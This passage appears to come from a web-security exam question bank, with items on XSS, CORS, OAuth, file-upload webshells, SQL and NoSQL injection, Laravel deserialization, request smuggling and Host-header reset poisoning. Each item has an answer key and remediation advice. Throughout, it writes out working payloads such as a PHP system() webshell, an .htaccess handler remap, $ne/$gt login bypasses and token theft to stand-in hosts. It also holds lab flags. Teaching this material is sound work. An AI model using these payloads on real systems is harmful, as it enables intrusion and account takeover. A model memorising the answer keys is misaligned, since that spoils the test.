          "The chain has three links: (1) the note template renders raw HTML — a stored XSS sink; (2) the CSP allowlists the CDN for scripts and keeps 'unsafe-eval', so loading AngularJS from that CDN and using an ng-csp expression executes arbitrary JavaScript through an allowlisted origin; (3) the payload runs in the moderator bot's admin session, fetches /admin/locker and exfiltrates it to your collector, where the leak file holds the flag. Fixing any single link kills the chain — but only fixing the sink (context-aware encoding, no raw HTML in notes) fixes the vulnerability class.",
      },
    },
    // ---- Q76 OAuth state / login CSRF ----
    {
      idx: 76,
      type: "mcq",
      domain: "JWT / OAuth / SSO",
      points: 10,
      prompt:
        "An OAuth client omits the state parameter in the authorization request. What is the practical attack?",
      options: [
        "Login CSRF: the attacker completes an authorization for THEIR account, feeds the callback (code) to the victim's browser, and the victim lands signed in as the attacker — then deposits cards, addresses and messages into an account the attacker reads.",
        "Stored XSS through the redirect URI, because state is normally the output-encoding marker.",
        "The id_token can be forged, since state carries the signature nonce.",
        "Rate-limit bypass on the token endpoint, since state is the per-client counter.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "state ties the callback to the request that started it; without it, anyone who can drive the victim's browser through the flow controls whose session gets established. Login CSRF looks harmless until you consider what users do inside an account they believe is theirs — entering payment data, uploading documents, chatting with support. The fix is a random, session-bound, single-use state (and nonce for OIDC), validated at the callback before any token exchange.",
      },
    },
    // ---- Q77 WordPress hardening (multi) ----
    {
      idx: 77,
      type: "multi",
      domain: "CMS & Framework Exploitation",
      points: 10,
      prompt:
        "You are hardening a WordPress deployment that must stay self-hosted. Which measures genuinely reduce risk? (Choose THREE.)",
      options: [
        "define('DISALLOW_FILE_EDIT', true) so the dashboard plugin/theme editor cannot rewrite executable code.",
        "Obscuring /wp-login.php behind a secret URL so attackers cannot find the login form.",
        "Removing unused plugins and themes entirely — a disabled plugin still ships exploitable code on disk.",
        "Renaming the default admin username monthly to defeat password spraying.",
        "Automatic minor and security updates for core and plugins, with a managed gate for major versions.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "The file editor turns any admin-session compromise (or weak admin password) into direct code execution — disable it. Unused extensions are pure attack surface whether active or not, because vulnerable code can still be reached directly; delete them. And the overwhelming majority of WordPress incidents chain an unpatched plugin, so automatic security updates close the window between disclosure and patch. Hiding the login URL is enumeration friction at best (xmlrpc.php and REST still authenticate), and renaming the admin user does nothing about spraying across thousands of accounts.",
      },
    },
    // ---- Q78 shipping threshold order of operations ----
    {
      idx: 78,
      type: "mcq",
      domain: "Business Logic Abuse",
      points: 10,
      prompt:
        "A store's checkout:\n\n" +
        "cart = load_cart()\n" +
        "shipping = 0 if cart.subtotal >= 100 else 9      # threshold decided HERE\n" +
        "total = apply_coupon(cart, coupon) + shipping    # coupon applied AFTER\n\n" +
        "What is the abuse?",
      options: [
        "Load the cart past $100 with cheap filler to lock in free shipping, then apply a coupon that drops the paid total — shipping was computed on the pre-coupon subtotal, so a $40 payment rides a $0 freight cost the store intended only for $100+ orders.",
        "Race two checkouts so each cart sees the other's subtotal and both get free shipping.",
        "Set the shipping country to one with negative VAT so the store credits shipping back.",
        "Overflow cart.subtotal into a negative int to receive free shipping plus a credit.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Business rules must be evaluated against the same final state the customer actually pays for. Deciding the shipping tier before discounts lets any coupon decouple the threshold from the payment — the store subsidizes freight on orders it would never have shipped free. The fix: compute the post-discount total first, then apply threshold rules to it. The race variant is a different (also real) bug class, and the other two are not what this code does.",
      },
    },
    // ---- Q79 SCENARIO reset token predictability ----
    {
      idx: 79,
      type: "scenario",
      domain: "Authentication & Session Attacks",
      points: 20,
      prompt: "HANDS-ON — Assess the real strength of the password-reset token.",
      scenario: {
        brief:
          "A helpdesk's password-reset flow mails an 8-character hex token. You have the source line that generates it and the mail log that timestamps the request for your victim. Judge the token's real strength.",
        artifacts: [
          {
            name: "reset.php (token generation)",
            body:
              "<?php\n" +
              "$token = substr(md5(uniqid()), 0, 8);   // emailed: /reset?t=<token>\n" +
              "$pdo->exec(\"UPDATE users SET reset_token='$token',\n" +
              "  reset_exp = NOW() + INTERVAL 24 HOUR WHERE email=?\");",
          },
          {
            name: "mail log",
            body:
              "2025-04-01 14:02:11 reset requested j.dahl@nordwind.example\n" +
              "2025-04-01 14:02:11 reset link https://helpdesk.nordwind.example/reset?t=<redacted>\n" +
              "2025-04-01 14:02:11 token delivered, expires in 24h",
          },
        ],
        task:
          "Which statement correctly assesses this token's resistance to guessing?",
        format: "Pick the correct option.",
      },
      options: [
        "Effectively none: uniqid() is derived from the current microsecond timestamp, so within the logged request second there are only about a million md5 candidates — an offline enumeration of 8-hex prefixes finds the token in seconds; the truncation compounds it.",
        "8 hex characters is 32 bits of entropy — acceptable against online guessing because the endpoint rate limits to a few tries per minute.",
        "md5 preimages are computationally hard, so the token is unguessable regardless of what uniqid() returns.",
        "The 24-hour expiry caps the attacker to roughly one guess per hour, making enumeration infeasible.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "uniqid() concatenates the current time in microseconds — it is a clock read, not randomness. Knowing the request second (the mail log hands you that) leaves ~10^6 possible inputs, and md5 of each is computed in microseconds: the whole space is enumerated offline in seconds, truncation only makes collisions easier, and then a single request resets the victim's password. The fix is one line: bin2hex(random_bytes(16)) (or random_bytes(32) raw), plus single-use tokens and short expiry. Entropy must come from a CSPRNG, never from time.",
      },
    },
    // ---- Q80 CORS origin reflection (ported) ----
    {
      idx: 80,
      type: "mcq",
      domain: "API Security",
      points: 10,
      prompt:
        "You probe a profile API and observe:\n\n" +
        "Request:  Origin: https://evil.example\n" +
        "Response: Access-Control-Allow-Origin: https://evil.example\n" +
        "          Access-Control-Allow-Credentials: true\n" +
        "          Vary: Origin\n\n" +
        "What is the impact?",
      options: [
        "Any origin can read credentialed responses: evil.example's JavaScript fetches /api/me with the victim's cookies attached and reads the body — reflecting Origin while allowing credentials converts every authenticated-data endpoint into cross-origin data theft.",
        "Nothing — CORS is a browser mechanism and this server is simply being permissive for its own subdomains.",
        "The Vary: Origin header disables caching for evil origins, which neutralizes the attack.",
        "It only affects preflight requests, and preflights never carry credentials.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Reflecting arbitrary Origin + Allow-Credentials: true is the CORS misconfiguration that pays bounties: the victim's browser believes the server intended evil.example to read the data, so it happily exposes response bodies to attacker script. Vary: Origin is cache correctness, not defense, and simple requests (GET with cookies) skip preflight entirely. The fix is an exact-match allowlist of origins (and only with credentials where genuinely required). Ported from the classic RED-201 CORS question, kept because it is still one of the most common real-world bounty findings.",
      },
    },
    // ---- Q81 getimagesize polyglot ----
    {
      idx: 81,
      type: "mcq",
      domain: "File Upload & Path Traversal",
      points: 10,
      prompt:
        "An avatar upload validates like this:\n\n" +
        "if (@getimagesize($_FILES['avatar']['tmp_name'])) {\n" +
        "    move_uploaded_file($_FILES['avatar']['tmp_name'],\n" +
        "        '/var/www/html/uploads/' . $_FILES['avatar']['name']);\n" +
        "}\n\n" +
        "Which upload executes PHP code?",
      options: [
        "A file starting with GIF89a followed by <?php system($_GET['c']);?>, saved with the name shell.php — getimagesize reads the GIF magic and passes the check, the extension survives, and the uploads directory executes PHP.",
        "A real photograph of a cat named shell.php — the magic bytes are genuine, so PHP executes the JPEG.",
        "A real GIF named shell.php.gif — double extensions are always executed by Apache in order.",
        "A PNG named avatar.png — passes validation and executes because PNG supports embedded scripts.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "getimagesize() answers 'is this an image?', not 'is this ONLY an image?' — a polyglot satisfies both worlds: image magic bytes for the check, PHP code for the interpreter, with the .php extension keeping the handler interested. The correct controls are an extension allowlist, content re-encoding (which destroys the appended code), random storage names outside the executable path, and disabling script execution in the upload directory. Real images without code, or correct extensions, execute nothing.",
      },
    },
    // ---- Q82 SCENARIO mass assignment fix ----
    {
      idx: 82,
      type: "scenario",
      domain: "API Security",
      points: 20,
      prompt: "HANDS-ON — Choose the fix that reliably kills the mass-assignment escalation.",
      scenario: {
        brief:
          "A user-profile endpoint is built with a too-convenient object copy. The mobile app only edits three fields — but nothing stops a crafted request from editing more, and the User model carries role and is_staff. Your job is to pick the remediation that provably closes it.",
        artifacts: [
          {
            name: "route (users/me)",
            body:
              "router.put('/api/v1/users/me', async (req, res) => {\n" +
              "  const u = await User.findById(req.user.id);\n" +
              "  Object.assign(u, req.body);          // ← everything\n" +
              "  await u.save();\n" +
              "  res.json({ ok: true });\n" +
              "});",
          },
          {
            name: "app traffic + model",
            body:
              "legit app request: { \"name\": \"Ada\", \"bio\": \"hiker\", \"avatar\": \"a1.png\" }\n" +
              "User model fields: name, bio, avatar, role, is_staff, stripe_customer_id",
          },
        ],
        task:
          "Which change reliably prevents privilege escalation while keeping the documented feature working?",
        format: "Pick the correct option.",
      },
      options: [
        "Copy only allowlisted fields — u.set(pick(req.body, ['name', 'bio', 'avatar'])) — mass assignment dies because unknown keys like role and is_staff never reach the model.",
        "Switch the route from PUT to PATCH — the PATCH verb instructs the framework to ignore unlisted fields.",
        "Object.freeze(req.body) so the assignment of extra properties fails silently.",
        "Reject any request whose JSON contains the substring 'role' at the WAF — string filtering is the standard fix.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The vulnerability is unfiltered binding of request data onto a privileged object; the only provable fix is binding an explicit allowlist of editable fields (or schema validation with additionalProperties: false enforced at the same layer). Verbs carry no such semantics, Object.freeze on the parsed body does not stop a copy that reads its keys, and WAF substring filters break on encoding and false positives while leaving is_staff wide open. Mass assignment has ended careers (the 2012 GitHub public-key incident being the canonical case) — and it is a one-line fix when caught at review.",
      },
    },
    // ---- Q83 second-order SQL injection ----
    {
      idx: 83,
      type: "mcq",
      domain: "Injection Mastery",
      points: 10,
      prompt:
        "Registration writes nicknames safely:\n\n" +
        "$stmt = $pdo->prepare(\"INSERT INTO users (email, nick) VALUES (?, ?)\");\n" +
        "$stmt->execute([$_POST['email'], $_POST['nick']]);\n\n" +
        "A monthly digest you can trigger with your read-only manager account then builds a neighbor query per stored user:\n\n" +
        "$q = \"SELECT id, email FROM users WHERE nick LIKE '%\" . $u['nick'] . \"%'\";\n" +
        "$rows = $pdo->query($q)->fetchAll();\n\n" +
        "You register a nickname that stores harmlessly as data. What is this bug class, and why did the safe INSERT not protect the digest?",
      options: [
        "Second-order (stored) SQL injection: the nickname reached the database safely as DATA, but the digest later interpolates the stored value into a fresh query as CODE — so the payload detonates in a different request, under a different code path, long after registration passed every validation.",
        "The INSERT was never safe — PDO prepare() merely escapes quotes, and the percent signs in your payload re-open the string literal at INSERT time.",
        "It is UNION injection inside the INSERT statement: the extra rows land in the users table and resurface in the digest.",
        "It is DOM-based injection: the digest renders nicknames into HTML and the payload runs in the manager's browser when the report loads.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Second-order injection is 'the data you validated becomes the code someone else executes': the INSERT binds the nickname as a value, but the digest trusts database contents enough to interpolate them back into SQL. A stored payload like x%' AND (SELECT SUBSTR(password,1,1) FROM accounts LIMIT 1)='a -- turns the digest into a boolean oracle you can read yourself, since your manager account triggers the report. Validation at the write path proves nothing about every future read path — the fix is to treat stored user data as untrusted in EVERY query (bind it, or allowlist the digest's matching criteria), not just at entry.",
      },
    },
    // ---- Q84 htaccess AddType re-mapping ----
    {
      idx: 84,
      type: "mcq",
      domain: "File Upload & Path Traversal",
      points: 10,
      prompt:
        "A partner portal stores uploads in /var/www/uploads/ on Apache 2.4 with mod_php and AllowOverride All. Validation rejects any filename whose extension is in this list — everything else is accepted:\n\n" +
        "$blocked = [\"php\", \"php3\", \"php4\", \"php5\", \"phps\", \"phtml\"];\n" +
        "if (in_array(strtolower(pathinfo($_FILES['f']['name'], PATHINFO_EXTENSION)), $blocked)) {\n" +
        "    die(\"rejected\");\n" +
        "}\n\n" +
        "Which upload achieves code execution?",
      options: [
        "Two steps: upload a .htaccess containing 'AddType application/x-httpd-php .png' — the check inspects only the final extension, and .htaccess passes — then upload shell.png containing <?php system($_GET['c']);?>; Apache now maps .png in that directory tree to the PHP handler, so /uploads/shell.png?c=id executes.",
        "Upload shell.png with PHP code inside directly — the extension passes the blocklist, and Apache executes it because the image handler falls back to PHP whenever the content starts with <?php.",
        "Upload .htaccess containing 'AddHandler server-parsed .png' — server-side includes tokenize the PNG's #directives and hand execution to mod_include.",
        "Send the upload with the request header Content-Type: application/x-httpd-php — Apache dispatches handlers from the client-supplied MIME type before consulting the extension mapping.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The blocklist audits filenames but forgets that Apache's behavior in a directory is itself controlled by a file you can upload: with AllowOverride All, an .htaccess (whose whole name passes an extension check) re-maps any extension to mod_php for that subtree — converting every later image upload into webshell delivery. This is server reconfiguration, not a forgotten extension, so even a perfect extension allowlist loses while dotfiles are storable. Fixes: reject dotfiles outright, set AllowOverride None with php_admin_flag engine off on the upload vhost, and store uploads outside the docroot.",
      },
    },
    // ---- Q85 PRACTICAL GraphQL hidden mutation ----
    {
      idx: 85,
      type: "practical",
      domain: "API Security",
      points: 30,
      prompt: "PRACTICAL LAB — Introspect the Ledgerline expenses GraphQL API, discover the ops mutation the public schema never mentions, and export the tenant audit bundle for the engagement seal.",
      practical: {
        brief:
          "Ledgerline runs an expenses portal whose web client talks to a GraphQL API on the staging host you are seated at. The published API docs are months stale, and the dev team 'hides' internal operations by simply not documenting them. Introspection is still enabled in staging. Your brief: enumerate the real schema, find the undocumented mutation, and invoke it to export the tenant audit bundle that carries the engagement seal.",
        task:
          "Explore the recon files for the endpoint and the exact introspection invocation, run the saved introspection query, identify the undocumented ops mutation, then invoke it over the same endpoint using the tenant slug recorded in the GraphQL log and recover the seal from the exported bundle.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ledgerline-stg",
          user: "recon",
          os: "Ubuntu 22.04 LTS",
          motd: "Ledgerline expenses staging - authorized assessment (simulation)",
          files: {
            "/home/recon/engagement.md":
              "Ledgerline expenses - GraphQL assessment (authorized).\n" +
              "API endpoint: http://127.0.0.1:9100/graphql (staging, introspection ON).\n" +
              "The public docs only cover the expense flows - devs hide internal\n" +
              "operations by not documenting them. Start with the saved\n" +
              "introspection query; the exact invocation used by the web client\n" +
              "is in .bash_history.\n",
            "/home/recon/introspect.json":
              "{\"query\":\"query { __schema { queryType { name } mutationType { name } mutationFields: __type(name: \\\"Mutation\\\") { fields { name isDeprecated } } } }\"}\n",
            "/home/recon/.bash_history":
              "curl http://127.0.0.1:9100/\n" +
              "curl -X POST http://127.0.0.1:9100/graphql -H \"Content-Type: application/json\" -d @/home/recon/introspect.json\n",
            "/opt/ledgerline/config/api.conf":
              "# ledgerline expenses api\n" +
              "BIND=127.0.0.1:9100\n" +
              "GRAPHIQL=off\n" +
              "INTROSPECTION=on     # staging only - turn off for prod!\n" +
              "TENANT=ledgerline-demo\n",
            "/opt/ledgerline/schema-notes.md":
              "# schema notes (internal - do not ship)\n" +
              "Public surface: createExpense, approveExpense, submitReport.\n" +
              "Internal ops (undocumented): opsExportTenantAudit(tenant: String!) -> String\n" +
              "  - exports the tenant audit bundle incl. the engagement seal\n" +
              "  - meant for the backoffice CLI; authorization was never wired up\n",
            "/var/log/ledgerline/graphql.log":
              "2025-04-03 08:41:02 POST /graphql query=IntrospectionQuery (200)\n" +
              "2025-04-03 08:55:47 POST /graphql query={ health } (200)\n" +
              "2025-04-03 09:02:19 POST /graphql mutation={ opsExportTenantAudit(tenant: \"ledgerline-demo\") } (200) [backoffice-cli]\n",
          },
          commands: {
            "curl http://127.0.0.1:9100/":
              "{\"service\":\"ledgerline-expenses\",\"api\":\"graphql\",\"hint\":\"POST {\\\"query\\\": ...} to /graphql\"}",
            "curl http://127.0.0.1:9100/graphql":
              "{\"errors\":[{\"message\":\"GET not supported - POST a JSON body {\\\"query\\\": \\\"...\\\"}\"}]}",
            "curl -X POST http://127.0.0.1:9100/graphql -H \"Content-Type: application/json\" -d @/home/recon/introspect.json":
              "{\"data\":{\"__schema\":{\"queryType\":{\"name\":\"Query\"},\"mutationType\":{\"name\":\"Mutation\"},\"mutationFields\":{\"fields\":[{\"name\":\"createExpense\",\"isDeprecated\":false},{\"name\":\"approveExpense\",\"isDeprecated\":false},{\"name\":\"submitReport\",\"isDeprecated\":false},{\"name\":\"opsExportTenantAudit\",\"isDeprecated\":true}]}}}}",
            "curl -X POST http://127.0.0.1:9100/graphql -H \"Content-Type: application/json\" -d":
              "{\"data\":{\"opsExportTenantAudit\":\"=== Ledgerline tenant audit bundle (ledgerline-demo) ===\\npolicy: staging export - authorized\\ntenant seal: rtd{hidden_graphql_mutation_tenant_leak}\\nrows: expenses=1412 approvals=311\\n=== end bundle ===\"}}",
            "curl -X POST http://127.0.0.1:9100/graphql -H 'Content-Type: application/json' -d":
              "{\"data\":{\"opsExportTenantAudit\":\"=== Ledgerline tenant audit bundle (ledgerline-demo) ===\\npolicy: staging export - authorized\\ntenant seal: rtd{hidden_graphql_mutation_tenant_leak}\\nrows: expenses=1412 approvals=311\\n=== end bundle ===\"}}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{hidden_graphql_mutation_tenant_leak}"],
        explain:
          "Introspection is the GraphQL attack surface in one query: the saved query enumerates the Mutation type and exposes opsExportTenantAudit — deprecated, undocumented, and with no server-side authorization behind it. The graphql log hands you the exact invocation shape and the tenant slug (ledgerline-demo), and replaying the mutation through the same curl prefix returns the audit bundle with the seal. 'Hidden by not documenting' is not access control: disable introspection in production, enforce field-level authorization on every resolver, and gate internal operations behind a real permission check instead of obscurity.",
      },
    },
    // ---- Q86 DOM clobbering kill-switch ----
    {
      idx: 86,
      type: "mcq",
      domain: "XSS & Client-Side Chains",
      points: 10,
      prompt:
        "A comment system server-renders comments with a strict tag allowlist (b, i, a — attributes stripped except href) and then a widget script initializes on every page load:\n\n" +
        "// comment-widget.js — runs AFTER the comment list is in the DOM\n" +
        "var opts = window.SANITIZER_CONFIG || { mode: \"strip\" };\n" +
        "if (opts.mode === \"strip\") { comment = sanitizeHTML(comment); }\n" +
        "container.innerHTML = comment;\n\n" +
        "Step 1: you post <b>hi</b><a id=\"SANITIZER_CONFIG\"></a> — it renders, because both tags are allowlisted. Step 2: on the next page view you post <img src=x onerror=alert(document.domain)> — and it executes. What happened?",
      options: [
        "DOM clobbering: the anchor's id=\"SANITIZER_CONFIG\" is promoted into a named property of window by the HTML named-access rules, so the widget's || fallback hands it the anchor element instead of the config object; opts.mode is undefined, the strict \"strip\" comparison fails, and the newly posted comment is assigned to innerHTML unsanitized.",
        "The sanitizer throws on the anchor's missing href attribute and the widget's try/catch falls through to rendering the raw comment — the anchor is merely malformed input that crashes the library.",
        "The allowlist treats links as trusted containers, so any markup posted inside or after an <a> element skips sanitization for the rest of the thread.",
        "Mutation XSS: the browser re-serializes the anchor into an executable element when the widget assigns innerHTML, mutating the harmless allowlisted tags into an img handler.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Named DOM access is the trap: any element with an id becomes window.<id>, so an allowlisted anchor can clobber the global the widget reads for its configuration. The || default only protects against the property being absent — a clobbered property is truthy (it is an element), so the code happily uses it and the mode check quietly fails open. Sanitization decisions must never be derived from the window namespace: keep the config inside module scope, validate its shape (an actual config object, not mere truthiness), and treat every innerHTML assignment as a sink that always receives encoded input.",
      },
    },
    // ---- Q87 MongoDB operator injection (multi) ----
    {
      idx: 87,
      type: "multi",
      domain: "Injection Mastery",
      points: 10,
      prompt:
        "An Express login handler passes the parsed JSON body straight into the query:\n\n" +
        "app.post('/api/login', async (req, res) => {\n" +
        "  const u = await db.collection('users').findOne({ user: req.body.user, pass: req.body.pass });\n" +
        "  if (u) createSession(res, u);\n" +
        "});\n\n" +
        "Passwords are stored as bcrypt strings and no type validation happens before the query. Which request bodies authenticate you as the admin account WITHOUT knowing any password? (Choose THREE.)",
      options: [
        "{\"user\":\"admin\",\"pass\":{\"$ne\":\"wrong\"}} — the $ne object turns the equality test into 'pass is not the string wrong', which the admin document satisfies, so findOne returns the admin row.",
        "{\"user\":\"admin' --\",\"pass\":\"x\"} — the SQL comment payload also breaks MongoDB's parser, letting the query through with the comment stripped.",
        "{\"$or\":[{\"user\":\"admin\"},{\"user\":\"root\"}],\"pass\":{\"$ne\":\"x\"}} — $or at the top level is a legal query operator, so the filter becomes (user=admin OR user=root) AND pass != x.",
        "{\"user\":\"admin\",\"pass\":{\"$eq\":\"x\"}} — $eq is itself an injected operator, and injecting any operator is enough to bypass the password check.",
        "{\"user\":\"admin\",\"pass\":{\"$gt\":\"\"}} — $gt against the empty string matches any non-empty string value, and the stored bcrypt hash is a non-empty string.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "MongoDB operator injection: because req.body.pass arrives as an object, the driver embeds it as query operators — $ne, $gt and $or comparisons all evaluate true against the admin's stored hash without ever knowing it, and findOne happily returns the admin document. $eq looks equally 'injected' but is semantically an exact match, so it succeeds only if x really is the password; and SQL payloads like admin' -- are inert strings in a document store. The fix is type discipline at the boundary — enforce String(user), String(pass) or schema validation before anything reaches the query builder.",
      },
    },
    // ---- Q88 Laravel APP_KEY cookie deserialization ----
    {
      idx: 88,
      type: "mcq",
      domain: "CMS & Framework Exploitation",
      points: 10,
      prompt:
        "You recover .env from an exposed .git directory of a Laravel 5.6.20 partner portal:\n\n" +
        "APP_KEY=base64:MDEyMzQ1Njc4OWFiY2RlZjAxMjM0NTY3ODlhYmNkZWY=\n\n" +
        "The framework version still decrypts the X-XSRF-TOKEN value submitted by the browser and passes the decrypted plaintext to unserialize() (CVE-2018-15133). What does possession of APP_KEY actually give you?",
      options: [
        "Remote code execution: APP_KEY backs both the AES-256-CBC encryption and the HMAC of the Crypt service, so you can wrap a PHP serialized POP gadget (PHPGGC's Laravel/RCE chains) in a validly-encrypted, correctly-MACed token and submit it as X-XSRF-TOKEN — the middleware decrypts it, the MAC verifies, and unserialize() inflates the gadget into code execution.",
        "Cookie tampering only: APP_KEY signs payloads but cannot encrypt new ones, so you can alter existing session values but never forge fresh ciphertext the MAC accepts.",
        "Nothing exploitable: APP_KEY is public-by-design material and the Crypt layer re-derives per-request keys from the environment.",
        "Direct database access: APP_KEY is the credential Laravel uses for its DB connection, so you can connect to the database and dump tables yourself.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "In Laravel the single APP_KEY is both the symmetric cipher key and the MAC key — possessing it makes you the encryptor, able to mint payloads indistinguishable from the app's own. Combined with the pre-5.6.30 code path that unserializes decrypted CSRF tokens (CVE-2018-15133), a PHPGGC Laravel/RCE gadget inside a valid envelope executes at decrypt time. The remediation stack: treat .env like a vault (never web-readable, never in VCS), rotate APP_KEY — which invalidates every encrypted cookie — and upgrade the framework so request data is never fed to unserialize() at all.",
      },
    },
    // ---- Q89 SCENARIO smuggling timing-oracle triage ----
    {
      idx: 89,
      type: "scenario",
      domain: "SSRF & Request Smuggling",
      points: 20,
      prompt: "HANDS-ON — Triage the timing evidence: is this deployment actually desynced, and if so, which class?",
      scenario: {
        brief:
          "You are assessing a two-tier shop deployment for HTTP request smuggling and want a victim-free verdict before reporting impact. You sent one crafted probe with conflicting framing headers and one clean control request, and recorded the outcomes below. Decide what the evidence proves.",
        artifacts: [
          {
            name: "your probe (raw request + outcome)",
            body:
              "POST /search HTTP/1.1\n" +
              "Host: shop.kobalt.example\n" +
              "Content-Type: application/x-www-form-urlencoded\n" +
              "Content-Length: 4\n" +
              "Transfer-Encoding: chunked\n" +
              "\n" +
              "1\\r\\nZ\\r\\nQ\n" +
              "\n" +
              "→ ~30 seconds of silence, then 502 Bad Gateway from the edge\n" +
              "  (edge log: upstream timeout while waiting for the app)",
          },
          {
            name: "control request (same backend, no header conflict)",
            body:
              "POST /search HTTP/1.1\n" +
              "Host: shop.kobalt.example\n" +
              "Content-Type: application/x-www-form-urlencoded\n" +
              "Content-Length: 7\n" +
              "\n" +
              "q=fjord\n" +
              "\n" +
              "→ 200 OK in 42 ms",
          },
          {
            name: "deployment notes",
            body:
              "edge : nginx 1.18 — frames request bodies by Content-Length when both\n" +
              "       CL and TE headers are present; keepalive connections to the app\n" +
              "app  : Node.js 18 (http module) — frames by Transfer-Encoding and\n" +
              "       ignores Content-Length whenever TE is present\n" +
              "no HTTP/2 between the tiers (plain HTTP/1.1 keepalive)",
          },
        ],
        task:
          "Which conclusion does the evidence justify, and why exactly did the probe stall?",
        format: "Pick the option that names the conclusion AND the correct mechanism.",
      },
      options: [
        "A CL.TE desync is confirmed: the edge forwarded only the 4 bytes Content-Length declared (1\\r\\nZ), the backend's chunked decoder consumed the chunk-size line and the 1-byte chunk Z, then blocked waiting for the CRLF terminator that was never forwarded — the 30-second silence is the backend read timeout, and the 42ms control response rules out a slow application.",
        "A TE.CL desync is confirmed: the edge honored the chunked encoding and the backend sat waiting for the 4 body bytes its Content-Length declared — but a TE-preferring edge would have parsed the trailing Q as the next chunk-size line and rejected the request instantly, so this mechanism cannot produce the observed stall.",
        "Not a desync: the 502 proves the edge correctly rejected the conflicting headers after its upstream timeout — a genuine rejection is an immediate 400 at the edge, not a half-minute hang followed by an upstream timeout.",
        "This is HTTP/2 request smuggling (h2.CL): the edge re-encodes proxied requests as HTTP/2 to the app — the notes state plain HTTP/1.1 keepalive between the tiers, and h2.CL requires an HTTP/2 ingress; the raw HTTP/1.1 evidence points at a classic CL/TE disagreement.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The timing oracle is the safest way to confirm a desync without touching anyone else's connection: one probe that hangs for exactly the backend timeout, plus an instant control, isolates the framing disagreement. Because the edge framed by CL, only 1\\r\\nZ reached the app; Node's TE-first parser consumed the size line and the chunk and then waited forever for the terminator — the stall itself is the CL.TE signature (the reverse class would have 400'd at the edge on the invalid chunk-size Q). The right follow-up is a differential confirmation on a sacrificial connection — smuggle a complete prefixed request and watch the next request's 400 — before reporting queue-poisoning impact. The fix is edge-side: reject or normalize requests carrying both Content-Length and Transfer-Encoding instead of silently preferring one framing.",
      },
    },
    // ---- Q90 password reset poisoning via Host header ----
    {
      idx: 90,
      type: "mcq",
      domain: "Authentication & Session Attacks",
      points: 10,
      prompt:
        "A password-reset flow builds its link from the request's Host header:\n\n" +
        "$token = bin2hex(random_bytes(32));\n" +
        "$db->exec(\"UPDATE users SET reset_token = ? WHERE email = ?\", [$token, $_POST['email']]);\n" +
        "$link = \"https://\" . $_SERVER['HTTP_HOST'] . \"/reset?t=$token\";\n" +
        "mail($_POST['email'], \"Password reset\", \"Click: $link\");\n\n" +
        "The app is served at https://helpdesk.kobalt.example with no virtual-host allowlist. How do you take over the account of j.dahl@kobalt.example?",
      options: [
        "Submit the reset request for the victim's email with a controlled Host: attacker.test header — the token is strong, but the emailed link now points to https://attacker.test/reset?t=<token>; when the victim clicks it, their valid single-use token is delivered to your server, and you replay it against the real host before it expires to set a password you choose.",
        "Brute force the 64-hex-character token: the reset endpoint has no rate limit, so the full keyspace is merely a matter of time.",
        "Poison the web cache so the victim's reset page is served from your domain and reads the token out of the URL fragment.",
        "Register a lookalike domain (kobalt-example-reset.com) and wait for the victim to mistype their email — the flow never confirms which address is on file.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The CSPRNG token is irrelevant if the delivery channel is attacker-controlled: the Host header is client-supplied data, and echoing it into an emailed absolute link hands the token to whoever set the header. The attack is one request — reset for the victim with Host: attacker.test — followed by waiting for the click. Defenses: build links from a configured base URL (never request headers), validate the Host against the expected vhost and reject anything else, and keep tokens single-use and short-lived (which this app at least does). Cache poisoning and brute force are the wrong mechanisms entirely.",
      },
    },
    // ---- Q91 promo on wallet top-up laundering ----
    {
      idx: 91,
      type: "mcq",
      domain: "Business Logic Abuse",
      points: 10,
      prompt:
        "A marketplace runs a welcome campaign: the code WELCOME20 takes 20% off any cart, validated server-side against the post-discount total. The cart accepts one item type the marketing team forgot to exclude:\n\n" +
        "POST /api/cart/items  { \"sku\": \"WALLET-CREDIT-500\", \"qty\": 1 }   // adds $500 of spendable wallet credit\n\n" +
        "Wallet credit is refundable to the original payment method within 30 days at full face value. What is the monetizable abuse?",
      options: [
        "Add $500 wallet credit, apply WELCOME20, and pay $400 — the credit lands at full face value, so refunding it returns $500 to your card: a clean $100 extraction per order, repeatable across accounts and payment methods.",
        "Apply WELCOME20 to twenty separate $25 orders — the discount stacks to 100% off without ever touching the wallet.",
        "Add the credit and pay, then fire two concurrent refund requests so the refund endpoint credits $1000 back in the same millisecond.",
        "Nothing — the total is validated server-side after the discount, and the $400 charge matches what the app expected.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Server-side total validation is not the issue — the discount is real; the flaw is applying it to a cash-equivalent SKU. Wallet credit converts a percentage discount into withdrawable money at face value, so the promotion's cost is unbounded and laundered through the refund path. This exact pattern (promotion + gift card or wallet top-up + refund) is a recurring critical bounty finding. The fix is commercial logic, not crypto: exclude cash-equivalent SKUs from every promotion at the pricing engine, and track the discounted amount separately from the credit balance so refunds never return money the customer never paid.",
      },
    },
    // ---- Q92 php://filter source disclosure ----
    {
      idx: 92,
      type: "mcq",
      domain: "File Upload & Path Traversal",
      points: 10,
      prompt:
        "A portal renders static pages like this:\n\n" +
        "$page = $_GET['page'];                          // expects 'about', 'contact', ...\n" +
        "include(\"/var/www/pages/\" . $page . \".php\");  // the app appends .php itself\n\n" +
        "You need the CONTENTS of /var/www/pages/init.php (it holds the DSN) — but including it just executes it. Which request discloses the source?",
      options: [
        "?page=php://filter/convert.base64-encode/resource=init — the filter wrapper streams init.php through base64 before include() ever parses it, and the app's appended .php simply completes the resource path; the response carries the encoded source, which you decode offline.",
